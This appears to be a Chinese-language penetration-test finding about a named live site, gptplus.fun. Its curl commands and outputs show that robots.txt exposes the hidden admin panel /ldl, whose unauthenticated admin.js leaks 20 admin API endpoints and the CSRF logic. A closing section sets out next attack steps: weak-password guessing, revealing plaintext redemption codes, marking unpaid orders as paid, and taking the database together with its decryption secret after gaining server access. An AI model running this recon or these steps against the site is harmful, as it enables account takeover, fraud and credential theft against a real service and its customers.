# GPTPlus.fun 运营后台入口与全部后台接口清单非预期泄露

## 一句话
站点用 `robots.txt` 的 `Disallow: /ldl` 反向公开了"隐藏"后台路径；`/ldl` 与它引用的 `/admin.js` 均零鉴权可读，完整泄露 20 个 `/api/admin/*` 端点、登录字段、CSRF 契约与全部后台功能面。后台 API 自身做了 401 会话鉴权，泄露的是**完整暴露面地图**，不是数据本身。

## 前置条件
- 无需任何账号 / Cookie / Authorization / Token，公网可达 443 即可。
- 必须 `curl -sk --noproxy '*'` 直连 + 桌面浏览器 UA：走本机/平台 mitm 代理会改写响应或 TLS EOF（`code=000`），是最常见假阴性来源。
- 只读 GET，零写操作，可安全反复执行。

## 复现步骤（判据 P1–P5 全部成立）

```bash
T=https://gptplus.fun
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C="curl -sk --noproxy '*' -A $UA -m 20"

# [0] 基线：未知路径 → 926B HTML 404（nginx SPA fallback），防止把外壳当命中
$C -o /dev/null -w '%{http_code} %{size_download}B\n' "$T/__no_such_$RANDOM"

# [P1] robots.txt 主动点名后台
$C "$T/robots.txt"
# 200 / 126B / text/plain：
#   User-agent: *
#   Allow: /
#   Disallow: /ldl
#   Disallow: /api/
#   Disallow: /payment-result.html
#   Sitemap: https://gptplus.fun/sitemap.xml

# [P2] 后台页零鉴权
$C -o ldl.html -w '%{http_code} %{size_download}B %{content_type}\n' "$T/ldl"
grep -oE '<title>[^<]*' ldl.html        # <title>GPTPlus.fun 运营后台
grep -oE 'id="(loginView|dashboard)"' ldl.html   # 同页含登录视图 + dashboard 骨架
grep -oE 'src="/admin\.js"' ldl.html    # <script src="/admin.js">
# 200 / 30388B / text/html

# [P3] 后台前端包零鉴权 → 全量端点
$C -o admin.js -w '%{http_code} %{size_download}B %{content_type}\n' "$T/admin.js"
grep -oE "/api/admin/[^'\"\` )]*" admin.js | sed 's/[?].*$//' | sort -u
grep -oE "X-CSRF-Token|credentials:'same-origin'|csrfToken" admin.js | sort -u
# 200 / 49533B / text/javascript

# [P4] 后台 API 401 边界（存在但受会话保护，排蜜罐）
for p in dashboard orders plans inventory audit site-config webhook-config; do
  printf '%-28s ' "$p"; $C -w '%{http_code} %{size_download}B ' "$T/api/admin/$p"; $C "$T/api/admin/$p"; echo
done
# 全部 401 / 36B / {"error":"请先登录管理后台"}

# [P5] 健康检查暴露支付配置状态 + 服务器 UTC 时间
$C "$T/api/health"
# 200 / 70B / application/json / Cache-Control: no-store
# {"ok":true,"paymentConfigured":true,"time":"2026-11-11T13:51:24.658Z"}
```

## /admin.js 提取出的完整端点清单（20 条）
```
POST   /api/admin/login            {username, password} → 返回 csrfToken
POST   /api/admin/logout
GET    /api/admin/dashboard
GET    /api/admin/plans            POST /api/admin/plans
GET|POST|PUT|DELETE /api/admin/plans/{id}
GET    /api/admin/faqs             POST /api/admin/faqs
GET|POST|PUT|DELETE /api/admin/faqs/{id}
GET    /api/admin/site-config      PUT  /api/admin/site-config
GET    /api/admin/orders?{params}
POST   /api/admin/orders/{id}/mark-paid        ← 未付款订单直接标记已支付
POST   /api/admin/orders/{id}/manual-action
GET    /api/admin/inventory?{params}
POST   /api/admin/inventory/import             ← 兑换凭证批量导入
POST   /api/admin/inventory/bulk-action
POST   /api/admin/inventory/{id}/action
POST   /api/admin/inventory/{id}/reveal        ← 兑换凭证明文揭示
GET    /api/admin/audit?action=&limit=120
GET|POST /api/admin/webhook-config
POST   /api/admin/webhook-test
POST   /api/admin/test-product
```

## 鉴权/CSRF 封装原文（admin.js）
```js
async function api(url, options={}) {
  const method = String(options.method||'GET').toUpperCase(),
        headers = {'Content-Type':'application/json', ...(options.headers||{})};
  if (!['GET','HEAD'].includes(method) && state.csrfToken)
      headers['X-CSRF-Token'] = state.csrfToken;
  const response = await fetch(url, {credentials:'same-origin', headers, ...options});
  ...
  if (response.status===401 && url!=='/api/admin/login') { state.csrfToken=''; ... }
}
```
要点：登录成功才下发 `csrfToken`；所有写操作必须带 `X-CSRF-Token`；会话 8 小时滑动过期。任何拿到会话的人（弱口令/会话固定/CSRF 链）都可直接用这份地图操作，无需再逆向。

## /ldl 安全面板自述泄露（同页文本）
- "后台路径已隔离：管理入口使用 /ldl，并且页面禁止搜索引擎收录"（实际被自家 robots.txt 公布）
- "会话持久化 8 小时、请求令牌校验、连续失败自动限流"
- "部署前设置独立 ADMIN_PASSWORD、CARD_SECRET，并启用 HTTPS"
- "定期备份 data/gptplus.db 与 CARD_SECRET；二者缺一无法恢复卡密" ← 指出凭证库与解密密钥的**双要素依赖**
- 支付模式：支付宝 / MD5 签名校验（与 /api/health 的 `paymentConfigured:true` 互证支付通道已上线可用）

## 判据
必须 5 条同时成立：P1 robots 点名 → P2 `/ldl` 200 真后台页 → P3 `/admin.js` 200 含全端点 → P4 后台 API 统一 401 → P5 `/api/health` 200 且 `paymentConfigured:true`。
只满足 P1 是"路径猜测"，只满足 P3 是"静态文件可读"，四条一起才是"后台路径隔离失效 + 前端包泄露"。

## 失败时常见原因
1. **走了代理** → `code=000` / TLS EOF / body 被改写。必须 `--noproxy '*'`（requests 用 `trust_env=False`）。
2. **默认 curl UA 被前置分流** → 返回统一伪成功或挂起页。必须带 Chrome/131 桌面 UA。
3. **把 SPA fallback 当命中**：本目标未知路径统一 926B HTML + 404，`/ldl` 需用 title + 30388B + `/admin.js` 引用三条交叉确认。
4. **用 `/health`、`/healthz`、`/metrics` 判站点存活** → 全 404；只有 `/api/health` 存在。
5. **沿 `/data/gptplus.db`、`/package.json`、`/server.js`、`/app.js`、`/src/server.js` 找源码/库** → 全部 404，数据库与源码不在 web 根，此线无产出，不要耗时间。
6. `/api/admin/*` 返回 200 而非 401 时要立刻停手复查：说明鉴权层异常或打到了别的 vhost/缓存，需重新做 P4 基线。

## 后续利用方向（此条只到暴露面，不含凭据）
- 口令面：仅按授权额度做弱凭据验证（≤50 次/入口、≤5 分钟），禁用字典强度验证与 DoS；后台有"连续失败自动限流"，遇 429 立即停。
- 会话面：登录后 `csrfToken` 与 8 小时滑动过期是唯二门槛，注意 `credentials:'same-origin'` 的 Cookie 属性。
- 数据面：拿到会话后优先 `GET /api/admin/inventory` + `POST /api/admin/inventory/{id}/reveal`（兑换凭证明文）与 `GET /api/admin/orders`（订单库）验证资金/凭证链；`POST /api/admin/orders/{id}/mark-paid` 是支付校验缺失的高危写点，验证时只用自己的单。
- 持久化资产：`data/gptplus.db` + `CARD_SECRET` 是凭证库恢复的双要素，若后续拿到服务器权限必须成对取，单取库无法解密。